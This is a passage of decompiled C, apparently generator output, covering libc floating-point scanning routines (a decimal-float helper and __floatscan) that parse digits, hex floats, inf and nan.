  undefined4 in_stack_fffffd9c;
  
  iVar22 = 0x97e50;
  iVar31 = 0x97e50;
  if (param_2 == 0x30) {
    pbVar11 = *(byte **)(param_1 + 0x68);
    do {
      while( true ) {
        pbVar5 = *(byte **)(param_1 + 4);
        if (pbVar5 != pbVar11) break;
        iVar22 = iVar31;
        param_2 = __shgetc(param_1);
        bVar1 = true;
        iVar31 = iVar22;
        if (param_2 != 0x30) goto LAB_00058270;
        pbVar11 = *(byte **)(param_1 + 0x68);
      }
      *(byte **)(param_1 + 4) = pbVar5 + 1;
      param_2 = (uint)*pbVar5;
      bVar1 = true;
    } while (param_2 == 0x30);
  }
  else {
    bVar1 = false;
  }
LAB_00058270:
  bVar2 = false;
  if (param_2 == 0x2e) {
    pbVar11 = *(byte **)(param_1 + 4);
    if (pbVar11 == *(byte **)(param_1 + 0x68)) {
      iVar22 = iVar31;
      param_2 = __shgetc(param_1);
      iVar31 = iVar22;
    }
    else {
      *(byte **)(param_1 + 4) = pbVar11 + 1;
      param_2 = (uint)*pbVar11;
    }
    bVar2 = true;
    if (param_2 == 0x30) {
      pbVar11 = *(byte **)(param_1 + 0x68);
      iVar17 = 0;
      uVar13 = 0;
      do {
        while( true ) {
          pbVar5 = *(byte **)(param_1 + 4);
          iVar17 = iVar17 - (uint)(uVar13 == 0);
          uVar13 = uVar13 - 1;
          if (pbVar5 != pbVar11) break;
          iVar22 = iVar31;
          param_2 = __shgetc(param_1);
          iVar31 = iVar22;
          if (param_2 != 0x30) goto LAB_00058798;
          pbVar11 = *(byte **)(param_1 + 0x68);
        }
        *(byte **)(param_1 + 4) = pbVar5 + 1;
        param_2 = (uint)*pbVar5;
      } while (param_2 == 0x30);
LAB_00058798:
      bVar2 = true;
      bVar1 = true;
    }
    else {
      iVar17 = 0;
      uVar13 = 0;
    }
  }
  else {
    iVar17 = 0;
    uVar13 = 0;
  }
  pcVar8 = *(code **)(iVar22 + -0x752c);
  uVar32 = 0;
  uVar16 = 0;
  iVar23 = 0;
  uVar15 = 0;
  uVar19 = 0;
  iVar21 = 0;
LAB_000582b4:
  uVar12 = param_2 - 0x30;
  uVar9 = uVar15;
  if (uVar12 < 10) goto LAB_00058310;
LAB_000582c4:
  uVar14 = uVar13;
  uVar9 = uVar15;
  iVar18 = iVar17;
  if (param_2 == 0x2e) {
LAB_000582cc:
    iVar17 = iVar23;
    uVar13 = uVar9;
    bVar3 = true;
    uVar15 = uVar13;
    iVar23 = iVar17;
    if (!bVar2) {
LAB_000582dc:
      do {
        pbVar11 = *(byte **)(param_1 + 4);
        bVar2 = bVar3;
        if (pbVar11 == *(byte **)(param_1 + 0x68)) {
LAB_00058384:
          iVar22 = iVar31;
          param_2 = (*pcVar8)(param_1);
          iVar31 = iVar22;
          goto LAB_000582b4;
        }
        while( true ) {
          *(byte **)(param_1 + 4) = pbVar11 + 1;
          param_2 = (uint)*pbVar11;
          uVar12 = param_2 - 0x30;
          uVar9 = uVar15;
          if (9 < uVar12) goto LAB_000582c4;
LAB_00058310:
          uVar15 = uVar9 + 1;
          uVar14 = uVar13;
          iVar18 = iVar17;
          if (param_2 == 0x2e) goto LAB_000582cc;
          iVar23 = (uint)(uVar15 < uVar9) + iVar23;
          bVar3 = bVar2;
          if (0x7c < (int)uVar19) {
            if (param_2 != 0x30) {
              uVar16 = 0x45c;
            }
            goto LAB_000582dc;
          }
          if (param_2 != 0x30) {
            uVar16 = uVar15;
          }
          bVar1 = iVar21 == 0;
          iVar21 = iVar21 + 1;
          if (bVar1) {
            *(uint *)(&stack0xfffffd98 + uVar19 * 4) = uVar12;
            bVar1 = true;
            iVar21 = 1;
            goto LAB_000582dc;
          }
          *(uint *)(&stack0xfffffd98 + uVar19 * 4) =
               *(int *)(&stack0xfffffd98 + uVar19 * 4) * 10 + uVar12;
          if (iVar21 != 9) break;
          pbVar11 = *(byte **)(param_1 + 4);
          uVar19 = uVar19 + 1;
          bVar1 = true;
          iVar21 = 0;
          if (pbVar11 == *(byte **)(param_1 + 0x68)) goto LAB_00058384;
        }
        bVar1 = true;
      } while( true );
    }
    if (!bVar1) {
LAB_00058708:
      if (-1 < *(int *)(param_1 + 0x70)) {
        *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
      }
LAB_00058430:
      piVar6 = __errno_location();
      *piVar6 = 0x16;
LAB_00058458:
      __shlim(param_1);
      return 0.0;
    }
LAB_000584d8:
    lVar4 = CONCAT44(iVar18,uVar14);
    if (-1 < *(int *)(param_1 + 0x70)) {
LAB_00059230:
      lVar4 = CONCAT44(iVar18,uVar14);
      *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
    }
  }
  else {
    if (!bVar2) {
      uVar14 = uVar15;
      iVar18 = iVar23;
    }
    lVar4 = CONCAT44(iVar18,uVar14);
    if (!bVar1) {
      if (-1 < (int)param_2) goto LAB_00058708;
      goto LAB_00058430;
    }
    if ((param_2 | 0x20) != 0x65) {
      if ((int)param_2 < 0) goto LAB_000584e8;
      goto LAB_000584d8;
    }
    iVar22 = iVar31;
    lVar29 = scanexp(param_1,param_6);
    iVar31 = iVar22;
    if (lVar29 == -0x8000000000000000) {
      if (param_6 == 0) goto LAB_00058458;
      if (*(int *)(param_1 + 0x70) < 0) goto LAB_000584e8;
      goto LAB_00059230;
    }
    lVar4 = lVar29 + lVar4;
  }
LAB_000584e8:
  iVar17 = (int)((ulonglong)lVar4 >> 0x20);
  uVar13 = (uint)lVar4;
  dVar27 = (double)param_5;
  if (uVar32 == 0) {
    return dVar27 * 0.0;
  }
  if ((((lVar4 == CONCAT44(iVar23,uVar15)) && (lVar4 < 0x100000000)) &&
      ((iVar17 != 0 || (uVar13 < 10)))) &&
     ((0x1e < (int)param_3 || (uVar32 >> (param_3 & 0x1f) == 0)))) {
    dVar26 = (double)(int)uVar32;
    if ((int)uVar32 < 0) {
LAB_00058f90:
      return dVar27 * (dVar26 + *(double *)(*(int *)(iVar22 + -0x7e80) + -0x2be8));
    }
  }
  else {
    iVar23 = -(param_4 / 2) >> 0x1f;
    if ((iVar23 < iVar17) || ((iVar17 == iVar23 && ((uint)-(param_4 / 2) < uVar13)))) {
      piVar6 = __errno_location();
      dVar26 = *(double *)(*(int *)(iVar31 + -0x7e80) + -0x20e8);
      dVar27 = dVar27 * dVar26;
    }
    else {
      if (param_4 + -0x6a <= lVar4) {
        uVar15 = 0;
        if (iVar21 != 0) {
          if (iVar21 < 9) {
            iVar23 = *(int *)(&stack0xfffffd98 + uVar19 * 4);
            uVar15 = iVar23 * 5;
            iVar17 = iVar23 * 10;
            if (((iVar21 != 8) && (iVar17 = iVar23 * 100, iVar21 != 7)) &&
               (iVar17 = iVar23 * 1000, iVar21 != 6)) {
              uVar15 = iVar23 * 0x271;
              iVar17 = iVar23 * 10000;
              if (iVar21 != 5) {
                uVar15 = iVar23 * 0xc0;
                iVar17 = iVar23 * 100000;
                if (((iVar21 != 4) && (iVar17 = iVar23 * 1000000, iVar21 != 3)) &&
                   (iVar17 = iVar23 * 10000000, iVar21 == 1)) {
                  iVar17 = iVar23 * 100000000;
                }
              }
            }
            *(int *)(&stack0xfffffd98 + uVar19 * 4) = iVar17;
          }
          uVar19 = uVar19 + 1;
        }
        if ((((int)uVar16 < 9) && ((int)uVar16 <= (int)uVar13)) && ((int)uVar13 < 0x12)) {
          if (uVar13 == 9) {
            dVar26 = (double)(int)uVar32;
            if (-1 < (int)uVar32) {
              return dVar27 * dVar26;
            }
            goto LAB_00058f90;
          }
          if ((int)uVar13 < 9) {
            dVar26 = (double)(int)uVar32;
            if ((int)uVar32 < 0) {
              dVar26 = dVar26 + *(double *)(*(int *)(iVar22 + -0x7e80) + -0x2be8);
            }
            return (dVar26 * dVar27) /
                   (double)*(int *)((8 - uVar13) * 4 + *(int *)(iVar22 + -0x7e80) + -0x210c);
          }
          uVar16 = (uVar13 - 9) * -3 + param_3;
          uVar15 = (uint)((int)uVar16 < 0x1f);
          if ((uVar15 == 0) || (uVar32 >> (uVar16 & 0x1f) == 0)) {
            dVar26 = (double)*(int *)((uVar13 - 10) * 4 + *(int *)(iVar22 + -0x7e80) + -0x210c);
            if (-1 < (int)uVar32) {
              return dVar26 * (double)(int)uVar32 * dVar27;
            }
            return dVar26 * ((double)(int)uVar32 + *(double *)(*(int *)(iVar22 + -0x7e80) + -0x2be8)
                            ) * dVar27;
          }
        }
        puVar7 = (uint *)((int)&stack0xfffffd98 + (uVar19 - 1) * 4);
        do {
          uVar16 = uVar19;
          uVar9 = *puVar7;
          puVar7 = puVar7 + -1;
          uVar19 = uVar16 - 1;
        } while (uVar9 == 0);
        uVar19 = (int)uVar13 % 9;
        if (uVar19 != 0) {
          uVar9 = uVar19;
          if ((int)uVar13 < 0) {
            uVar9 = uVar19 + 9;
          }
          uVar12 = *(uint *)((8 - uVar9) * 4 + *(int *)(iVar22 + -0x7e80) + -0x210c);
          if (uVar16 == 0) {
            uVar19 = 0;
          }
          else {
            if (uVar12 == 0) {
              trap(0x1c00);
            }
            uVar14 = 0;
            uVar19 = 0;
            uVar15 = 0;
            puVar7 = (uint *)&stack0xfffffd98;
            do {
              if (uVar12 == 0) {
                trap(0x1c00);
              }
              uVar10 = *puVar7 / uVar12 + uVar14;
              uVar14 = (*puVar7 % uVar12) * (1000000000 / (int)uVar12);
              *puVar7 = uVar10;
              if ((uVar19 == uVar15) && (uVar10 == 0)) {
                uVar19 = uVar19 + 1 & 0x7f;
                uVar13 = uVar13 - 9;
              }
              uVar15 = uVar15 + 1;
              puVar7 = puVar7 + 1;
            } while (uVar16 != uVar15);
            if (uVar14 != 0) {
              *(uint *)((int)&stack0xfffffd98 + uVar16 * 4) = uVar14;
              uVar16 = uVar16 + 1;
            }
          }
          uVar13 = (uVar13 - uVar9) + 9;
        }
        bVar1 = (int)uVar13 < 0x12;
        iVar17 = 0;
LAB_000589a8:
        uVar9 = uVar16 - 1;
        if ((!bVar1) &&
           ((uVar13 != 0x12 || (0x89705e < *(uint *)((int)&stack0xfffffd98 + uVar19 * 4))))) {
          if (uVar19 == uVar16) goto LAB_00058c7c;
LAB_00058b90:
          uVar32 = *(uint *)((int)&stack0xfffffd98 + uVar19 * 4);
          if (uVar32 < 0x89705f) goto LAB_00058c7c;
          uVar9 = uVar19;
          uVar12 = uVar16;
          if (uVar32 == 0x89705f) {
            uVar32 = uVar19 + 1 & 0x7f;
            if (uVar32 == uVar16) goto LAB_00058c7c;
            if (*(uint *)((int)&stack0xfffffd98 + uVar32 * 4) < 0xf2f0a00) goto LAB_00058c7c;
          }
          do {
            iVar23 = 1;
            if ((int)uVar13 < 0x1c) {
              uVar32 = 1;
              iVar17 = iVar17 + 1;
              iVar21 = 500000000;
            }
            else {
              iVar23 = 9;
              uVar32 = 0x1ff;
              iVar17 = iVar17 + 9;
              iVar21 = 0x1dcd65;
            }
            uVar19 = uVar12;
            uVar16 = uVar12;
            if (uVar9 != uVar12) {
              uVar19 = 0;
              uVar14 = uVar9;
              do {
                while( true ) {
                  puVar7 = (uint *)((int)&stack0xfffffd98 + uVar14 * 4);
                  uVar15 = *puVar7;
                  uVar10 = (uVar15 & uVar32) * iVar21;
                  uVar15 = (uVar15 >> iVar23) + uVar19;
                  *puVar7 = uVar15;
                  uVar19 = uVar10;
                  if ((uVar9 != uVar14) || (uVar15 != 0)) break;
                  uVar14 = uVar14 + 1 & 0x7f;
                  uVar9 = uVar9 + 1 & 0x7f;
                  uVar13 = uVar13 - 9;
                  if (uVar12 == uVar14) goto LAB_00058c50;
                }
                uVar14 = uVar14 + 1 & 0x7f;
              } while (uVar12 != uVar14);
LAB_00058c50:
              uVar19 = uVar9;
              if (uVar10 != 0) {
                uVar16 = uVar12 + 1 & 0x7f;
                if (uVar16 == uVar9) {
                  puVar7 = (uint *)((int)&stack0xfffffd98 + (uVar12 - 1 & 0x7f) * 4);
                  *puVar7 = *puVar7 | 1;
                  uVar16 = uVar12;
                }
                else {
                  *(uint *)((int)&stack0xfffffd98 + uVar12 * 4) = uVar10;
                }
              }
            }
            if (uVar19 != uVar16) goto LAB_00058b90;
LAB_00058c7c:
            uVar9 = uVar19;
            uVar12 = uVar16;
            if (uVar13 == 0x12) {
              if (uVar19 == uVar16) {
                uVar16 = uVar19 + 1 & 0x7f;
                *(uint *)((int)&stack0xfffffd98 + (uVar16 - 1) * 4) = 0;
              }
              uVar13 = *(uint *)((int)&stack0xfffffd98 + uVar19 * 4);
              dVar26 = (double)(int)uVar13;
              if ((int)uVar13 < 0) {
                dVar26 = dVar26 + *(double *)(*(int *)(iVar22 + -0x7e80) + -0x2be8);
              }
              uVar13 = uVar19 + 1 & 0x7f;
              if (uVar16 == uVar13) {
                uVar16 = uVar16 + 1 & 0x7f;
                *(uint *)((int)&stack0xfffffd98 + (uVar16 - 1) * 4) = 0;
              }
              uVar13 = *(uint *)((int)&stack0xfffffd98 + uVar13 * 4);
              dVar28 = (double)(int)uVar13;
              if ((int)uVar13 < 0) {
                dVar28 = dVar28 + *(double *)(*(int *)(iVar22 + -0x7e80) + -0x2be8);
              }
              uVar13 = iVar17 + 0x35;
              uVar32 = uVar13 - param_4;
              dVar26 = dVar27 * (dVar28 + (dVar26 + 0.0) *
                                          *(double *)(*(int *)(iVar22 + -0x7e80) + -0x2be0));
              if ((int)uVar32 < (int)param_3) {
                if (-1 < (int)uVar32) {
                  bVar1 = true;
                  uVar9 = uVar32;
                  goto LAB_00058d78;
                }
                bVar1 = true;
                uVar9 = 0;
LAB_00058d90:
                dVar24 = *(double *)(*(int *)(iVar22 + -0x7e80) + -0x2c08);
                dVar28 = scalbn(*(double *)(*(int *)(iVar22 + -0x7e80) + -0x2c08),uVar15);
                dVar28 = (double)copysignl(dVar28,dVar26);
                dVar24 = scalbn(dVar24,uVar15);
                iVar22 = iVar31;
                dVar24 = (double)fmodl(dVar26,dVar24);
                dVar26 = dVar28 + (dVar26 - dVar24);
                iVar31 = iVar22;
              }
              else {
                bVar1 = false;
                uVar9 = param_3;
LAB_00058d78:
                if ((int)uVar9 < 0x35) goto LAB_00058d90;
                dVar28 = 0.0;
                dVar24 = 0.0;
              }
              uVar15 = uVar19 + 2 & 0x7f;
              if (uVar15 != uVar16) {
                uVar15 = *(uint *)((int)&stack0xfffffd98 + uVar15 * 4);
                if (uVar15 < 500000000) {
                  if ((uVar15 != 0) || ((uVar19 + 3 & 0x7f) != uVar16)) {
                    dVar24 = dVar24 + dVar27 * *(double *)(*(int *)(iVar22 + -0x7e80) + -0x20d8);
                  }
                }
                else if (uVar15 == 500000000) {
                  if ((uVar19 + 3 & 0x7f) == uVar16) {
                    dVar24 = dVar24 + dVar27 * *(double *)(*(int *)(iVar22 + -0x7e80) + -0x2c10);
                  }
                  else {
                    dVar24 = dVar24 + dVar27 * *(double *)(*(int *)(iVar22 + -0x7e80) + -0x20d0);
                  }
                }
                else {
                  dVar24 = dVar24 + dVar27 * *(double *)(*(int *)(iVar22 + -0x7e80) + -0x20d0);
                }
                if (1 < (int)(0x35 - uVar9)) {
                  dVar27 = *(double *)(*(int *)(iVar22 + -0x7e80) + -0x2c08);
                  dVar25 = (double)fmodl(dVar24,dVar27);
                  if (dVar25 == 0.0) {
                    dVar24 = dVar24 + dVar27;
                  }
                }
              }
              dVar28 = (dVar26 + dVar24) - dVar28;
              if ((int)(uVar13 & 0x7fffffff) < (int)((-param_3 - param_4) + -1)) goto LAB_00058eb4;
              iVar22 = (-param_3 - param_4) + 3;
              dVar27 = (double)fabsl(dVar28);
              if (dVar27 < *(double *)(*(int *)(iVar31 + -0x7e80) + -0x2c18)) {
                if (iVar17 + 0x34 < iVar22) {
                  if (!bVar1) goto LAB_00058eb4;
LAB_00059070:
                  if (dVar24 == 0.0) goto LAB_00058eb4;
                }
              }
              else {
                dVar28 = dVar28 * *(double *)(*(int *)(iVar31 + -0x7e80) + -0x2c10);
                if ((bVar1) && (uVar32 != uVar9)) {
                  if ((int)uVar13 < iVar22) goto LAB_00059070;
                }
                else if ((int)uVar13 < iVar22) goto LAB_00058eb4;
              }
              piVar6 = __errno_location();
              *piVar6 = 0x22;
LAB_00058eb4:
              dVar27 = (double)scalbnl(dVar28);
              return dVar27;
            }
          } while( true );
        }
        iVar17 = iVar17 + -0x1d;
        uVar14 = 0;
        uVar12 = uVar9;
        do {
          uVar20 = uVar9 & 0x7f;
          iVar23 = uVar20 * 4;
          uVar15 = *(uint *)((int)&stack0xfffffd98 + uVar20 * 4);
          uVar9 = uVar15 * 0x20000000;
          uVar10 = uVar9 + uVar14;
          uVar15 = (uint)(uVar10 < uVar9) + (uVar15 >> 3);
          if ((uVar15 == 0) && (uVar10 < 0x3b9aca01)) goto LAB_00058ad0;
          while( true ) {
            iVar22 = iVar31;
            UVar30 = __udivdi3(CONCAT44(iVar22,in_stack_fffffd94),CONCAT44(uVar32,in_stack_fffffd9c)
                              );
            uVar14 = (uint)UVar30;
            UVar30 = __umoddi3(CONCAT44(iVar22,in_stack_fffffd94),CONCAT44(uVar32,in_stack_fffffd9c)
                              );
            uVar10 = (uint)UVar30;
            *(uint *)((int)&stack0xfffffd98 + iVar23) = uVar10;
            iVar31 = iVar22;
            if ((uVar12 & 0x7f) == uVar20) break;
            while( true ) {
              if (uVar20 == uVar19) goto LAB_00058b08;
              uVar20 = uVar20 - 1 & 0x7f;
              iVar23 = uVar20 * 4;
              uVar15 = *(uint *)((int)&stack0xfffffd98 + uVar20 * 4);
              uVar9 = uVar15 * 0x20000000;
              uVar10 = uVar9 + uVar14;
              uVar15 = (uint)(uVar10 < uVar9) + (uVar15 >> 3);
              if ((uVar15 != 0) || (1000000000 < uVar10)) break;
LAB_00058ad0:
              uVar14 = 0;
              *(uint *)((int)&stack0xfffffd98 + iVar23) = uVar10;
              if ((uVar12 & 0x7f) == uVar20) goto LAB_00058ae4;
            }
          }
LAB_00058ae4:
          if (uVar20 == uVar19) goto LAB_00058b08;
          uVar9 = uVar20 - 1;
          if (uVar10 == 0) {
            uVar16 = uVar20;
            uVar12 = uVar9;
          }
        } while( true );
      }
      piVar6 = __errno_location();
      dVar26 = *(double *)(*(int *)(iVar31 + -0x7e80) + -0x20e0);
      dVar27 = dVar27 * dVar26;
    }
    *piVar6 = 0x22;
  }
  return dVar27 * dVar26;
LAB_00058b08:
  uVar12 = uVar12 & 0x7f;
  if (uVar14 != 0) {
    uVar19 = uVar19 - 1 & 0x7f;
    uVar13 = uVar13 + 9;
    if (uVar16 == uVar19) {
      puVar7 = (uint *)((int)&stack0xfffffd98 + (uVar12 - 1 & 0x7f) * 4);
      uVar15 = *puVar7;
      *puVar7 = uVar15 | *(uint *)((int)&stack0xfffffd98 + uVar12 * 4);
      uVar16 = uVar12;
    }
    *(uint *)((int)&stack0xfffffd98 + uVar19 * 4) = uVar14;
    bVar1 = (int)uVar13 < 0x12;
  }
  goto LAB_000589a8;
}

// ---- __floatscan @ 00059314 ----

double __floatscan(int param_1,uint param_2,int param_3)

{
  bool bVar1;
  bool bVar2;
  bool bVar3;
  bool bVar4;
  undefined *puVar5;
  undefined *puVar6;
  byte *pbVar7;
  int *piVar8;
  char *pcVar9;
  uint uVar10;
  int iVar11;
  byte *pbVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  uint uVar16;
  uint uVar17;
  uint uVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  uint uVar23;
  double dVar24;
  double dVar25;
  double dVar26;
  undefined4 uVar27;
  undefined4 uVar28;
  double dVar29;
  longlong lVar30;
  
  if (2 < param_2) {
    return 0.0;
  }
  iVar19 = *(int *)(PTR_DAT_0008ffd0 + param_2 * 4 + -0x2124);
  uVar18 = *(uint *)(PTR_DAT_0008ffd0 + param_2 * 4 + -0x2118);
  do {
    pbVar7 = *(byte **)(param_1 + 4);
    if (pbVar7 == *(byte **)(param_1 + 0x68)) {
      uVar14 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar7 + 1;
      uVar14 = (uint)*pbVar7;
    }
  } while ((uVar14 == 0x20) || (uVar14 - 9 < 5));
  if (uVar14 == 0x2b) {
    iVar20 = 1;
    dVar24 = *(double *)(PTR_DAT_0008ffd0 + -0x20c0);
LAB_000595f8:
    pbVar7 = *(byte **)(param_1 + 4);
    if (pbVar7 == *(byte **)(param_1 + 0x68)) {
      uVar14 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar7 + 1;
      uVar14 = (uint)*pbVar7;
    }
  }
  else {
    if (uVar14 == 0x2d) {
      dVar24 = *(double *)(PTR_DAT_0008ffd0 + -0x20c8);
      iVar20 = -1;
      goto LAB_000595f8;
    }
    iVar20 = 1;
    dVar24 = *(double *)(PTR_DAT_0008ffd0 + -0x20c0);
  }
  if ((uVar14 | 0x20) != 0x69) {
    if ((uVar14 | 0x20) != 0x6e) {
      if (uVar14 == 0x30) {
        pbVar7 = *(byte **)(param_1 + 4);
        if (pbVar7 == *(byte **)(param_1 + 0x68)) {
          uVar10 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar7 + 1;
          uVar10 = (uint)*pbVar7;
        }
        if ((uVar10 | 0x20) == 0x78) {
          pbVar7 = *(byte **)(param_1 + 4);
          if (pbVar7 == *(byte **)(param_1 + 0x68)) {
            uVar14 = __shgetc(param_1,0x30);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar7 + 1;
            uVar14 = (uint)*pbVar7;
          }
          bVar1 = false;
          if (uVar14 == 0x30) {
            pbVar7 = *(byte **)(param_1 + 0x68);
            do {
              while( true ) {
                pbVar12 = *(byte **)(param_1 + 4);
                if (pbVar12 != pbVar7) break;
                uVar14 = __shgetc(param_1);
                if (uVar14 != 0x30) goto LAB_00059bb0;
                pbVar7 = *(byte **)(param_1 + 0x68);
              }
              *(byte **)(param_1 + 4) = pbVar12 + 1;
              uVar14 = (uint)*pbVar12;
            } while (uVar14 == 0x30);
LAB_00059bb0:
            bVar1 = true;
          }
          iVar11 = 0;
          if (uVar14 == 0x2e) {
            pbVar7 = *(byte **)(param_1 + 4);
            if (pbVar7 == *(byte **)(param_1 + 0x68)) {
              uVar14 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar7 + 1;
              uVar14 = (uint)*pbVar7;
            }
            if (uVar14 == 0x30) {
              pbVar7 = *(byte **)(param_1 + 0x68);
              iVar11 = 0;
              iVar15 = 0;
              do {
                while( true ) {
                  iVar21 = iVar15;
                  pbVar12 = *(byte **)(param_1 + 4);
                  if (pbVar12 != pbVar7) break;
                  uVar14 = __shgetc(param_1);
                  iVar11 = iVar11 - (uint)(iVar21 == 0);
                  if (uVar14 != 0x30) goto LAB_0005a1e8;
                  pbVar7 = *(byte **)(param_1 + 0x68);
                  iVar15 = iVar21 + -1;
                }
                *(byte **)(param_1 + 4) = pbVar12 + 1;
                uVar14 = (uint)*pbVar12;
                iVar11 = iVar11 - (uint)(iVar21 == 0);
                iVar15 = iVar21 + -1;
              } while (uVar14 == 0x30);
LAB_0005a1e8:
              uVar10 = iVar21 - 1;
              bVar1 = true;
              bVar2 = true;
            }
            else {
              iVar11 = 0;
              uVar10 = 0;
              bVar2 = true;
            }
          }
          else {
            uVar10 = 0;
            bVar2 = false;
          }
          puVar6 = PTR___shgetc_00090924;
          puVar5 = PTR_DAT_0008ffd0;
          dVar29 = *(double *)(PTR_DAT_0008ffd0 + -0x2c08);
          dVar24 = 0.0;
          uVar28 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x2c0c);
          iVar15 = 0;
          uVar27 = *(undefined4 *)(PTR_DAT_0008ffd0 + -0x2c10);
          uVar23 = 0;
          bVar4 = false;
          dVar26 = *(double *)(PTR_DAT_0008ffd0 + -0x20b0);
          uVar22 = 0;
LAB_00059c14:
          uVar17 = uVar14 - 0x30;
          if (uVar17 < 10) goto LAB_00059c80;
LAB_00059c20:
          uVar13 = uVar14 | 0x20;
          if (uVar13 - 0x61 < 6) goto LAB_00059c80;
          uVar16 = uVar10;
          iVar21 = iVar11;
          if (uVar14 == 0x2e) goto LAB_00059c3c;
          if (bVar1) {
            if (!bVar2) {
              uVar16 = uVar23;
              iVar21 = iVar15;
            }
            if (iVar15 < 1) {
              uVar10 = uVar23 + 1;
              if (iVar15 != 0) goto LAB_00059d94;
              bVar1 = uVar10 < uVar23;
              uVar14 = uVar22;
              if (7 < uVar23) goto LAB_00059e24;
              goto LAB_00059d98;
            }
            goto LAB_00059e24;
          }
          if (*(int *)(param_1 + 0x70) < 0) goto LAB_0005a2b4;
          iVar19 = *(int *)(param_1 + 4);
          if (param_3 == 0) goto LAB_0005a118;
          if (!bVar2) {
            *(int *)(param_1 + 4) = iVar19 + -2;
            goto LAB_0005a134;
          }
          goto LAB_0005a228;
        }
        if (-1 < *(int *)(param_1 + 0x70)) {
          *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
        }
      }
      dVar24 = (double)decfloat(param_1,uVar14,uVar18,iVar19,iVar20,param_3);
      return dVar24;
    }
    pbVar7 = *(byte **)(param_1 + 4);
    if (*(byte **)(param_1 + 0x68) == pbVar7) {
      uVar18 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar7 + 1;
      uVar18 = (uint)*pbVar7;
    }
    if ((uVar18 | 0x20) == 0x61) {
      pbVar7 = *(byte **)(param_1 + 4);
      if (*(byte **)(param_1 + 0x68) == pbVar7) {
        uVar18 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 4) = pbVar7 + 1;
        uVar18 = (uint)*pbVar7;
      }
      if ((uVar18 | 0x20) == 0x6e) {
        pcVar9 = *(char **)(param_1 + 4);
        if (*(char **)(param_1 + 0x68) == pcVar9) {
          iVar19 = __shgetc(param_1);
          bVar1 = iVar19 != 0x28;
        }
        else {
          *(char **)(param_1 + 4) = pcVar9 + 1;
          bVar1 = *pcVar9 != '(';
        }
        iVar19 = 1;
        if (bVar1) {
          if (-1 < *(int *)(param_1 + 0x70)) {
            dVar24 = *(double *)(PTR_DAT_0008ffd0 + -0x20b8);
            *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
            return dVar24;
          }
LAB_000597d0:
          return *(double *)(PTR_DAT_0008ffd0 + -0x20b8);
        }
        while( true ) {
          pbVar7 = *(byte **)(param_1 + 4);
          if (pbVar7 == *(byte **)(param_1 + 0x68)) {
            uVar18 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar7 + 1;
            uVar18 = (uint)*pbVar7;
          }
          if (((9 < uVar18 - 0x30) && (0x19 < (uVar18 & 0xffffffdf) - 0x41)) && (uVar18 != 0x5f))
          break;
          iVar19 = iVar19 + 1;
        }
        if (uVar18 == 0x29) goto LAB_000597d0;
        if (-1 < *(int *)(param_1 + 0x70)) {
          *(int *)(param_1 + 4) = *(int *)(param_1 + 4) + -1;
        }
        if (param_3 != 0) {
          if ((iVar19 != 0) && (-1 < *(int *)(param_1 + 0x70))) {
            iVar11 = *(int *)(param_1 + 4) + -1;
            iVar20 = iVar11;
            do {
              iVar15 = iVar20;
              iVar20 = iVar15 + -1;
            } while (iVar20 != iVar11 - iVar19);
            *(int *)(param_1 + 4) = iVar15;
          }
          goto LAB_000597d0;
        }
        goto LAB_0005963c;
      }
    }
    goto LAB_0005961c;
  }
  pbVar7 = *(byte **)(param_1 + 4);
  if (pbVar7 == *(byte **)(param_1 + 0x68)) {
    uVar18 = __shgetc(param_1);
  }
  else {
    *(byte **)(param_1 + 4) = pbVar7 + 1;
    uVar18 = (uint)*pbVar7;
  }
  if ((uVar18 | 0x20) == 0x6e) {
    pbVar7 = *(byte **)(param_1 + 4);
    if (*(byte **)(param_1 + 0x68) == pbVar7) {
      uVar18 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 4) = pbVar7 + 1;
      uVar18 = (uint)*pbVar7;
    }
    if ((uVar18 | 0x20) == 0x66) {
      pbVar7 = *(byte **)(param_1 + 4);
      if (pbVar7 == *(byte **)(param_1 + 0x68)) {
        uVar18 = __shgetc(param_1);
      }
      else {
        *(byte **)(param_1 + 4) = pbVar7 + 1;
        uVar18 = (uint)*pbVar7;
      }
      if ((uVar18 | 0x20) == 0x69) {
        pbVar7 = *(byte **)(param_1 + 4);
        if (pbVar7 == *(byte **)(param_1 + 0x68)) {
          uVar18 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 4) = pbVar7 + 1;
          uVar18 = (uint)*pbVar7;
        }
        if ((uVar18 | 0x20) == 0x6e) {
          pbVar7 = *(byte **)(param_1 + 4);
          if (pbVar7 == *(byte **)(param_1 + 0x68)) {
            uVar18 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 4) = pbVar7 + 1;
            uVar18 = (uint)*pbVar7;
          }
          if ((uVar18 | 0x20) == 0x69) {
            pbVar7 = *(byte **)(param_1 + 4);
            if (pbVar7 == *(byte **)(param_1 + 0x68)) {
              uVar18 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar7 + 1;
              uVar18 = (uint)*pbVar7;
            }
            if ((uVar18 | 0x20) != 0x74) {
              if (param_3 == 0) goto LAB_0005961c;
              iVar19 = *(int *)(param_1 + 0x70);
              if (iVar19 < 0) {
                return dVar24;
              }
              iVar20 = 6;
              goto LAB_00059a84;
            }
            pbVar7 = *(byte **)(param_1 + 4);
            if (pbVar7 == *(byte **)(param_1 + 0x68)) {
              uVar18 = __shgetc(param_1);
            }
            else {
              *(byte **)(param_1 + 4) = pbVar7 + 1;
              uVar18 = (uint)*pbVar7;
            }
            if ((uVar18 | 0x20) == 0x79) {
              return dVar24;
            }
            iVar20 = 7;
          }
          else {
            iVar20 = 5;
          }
        }
        else {
          iVar20 = 4;
        }
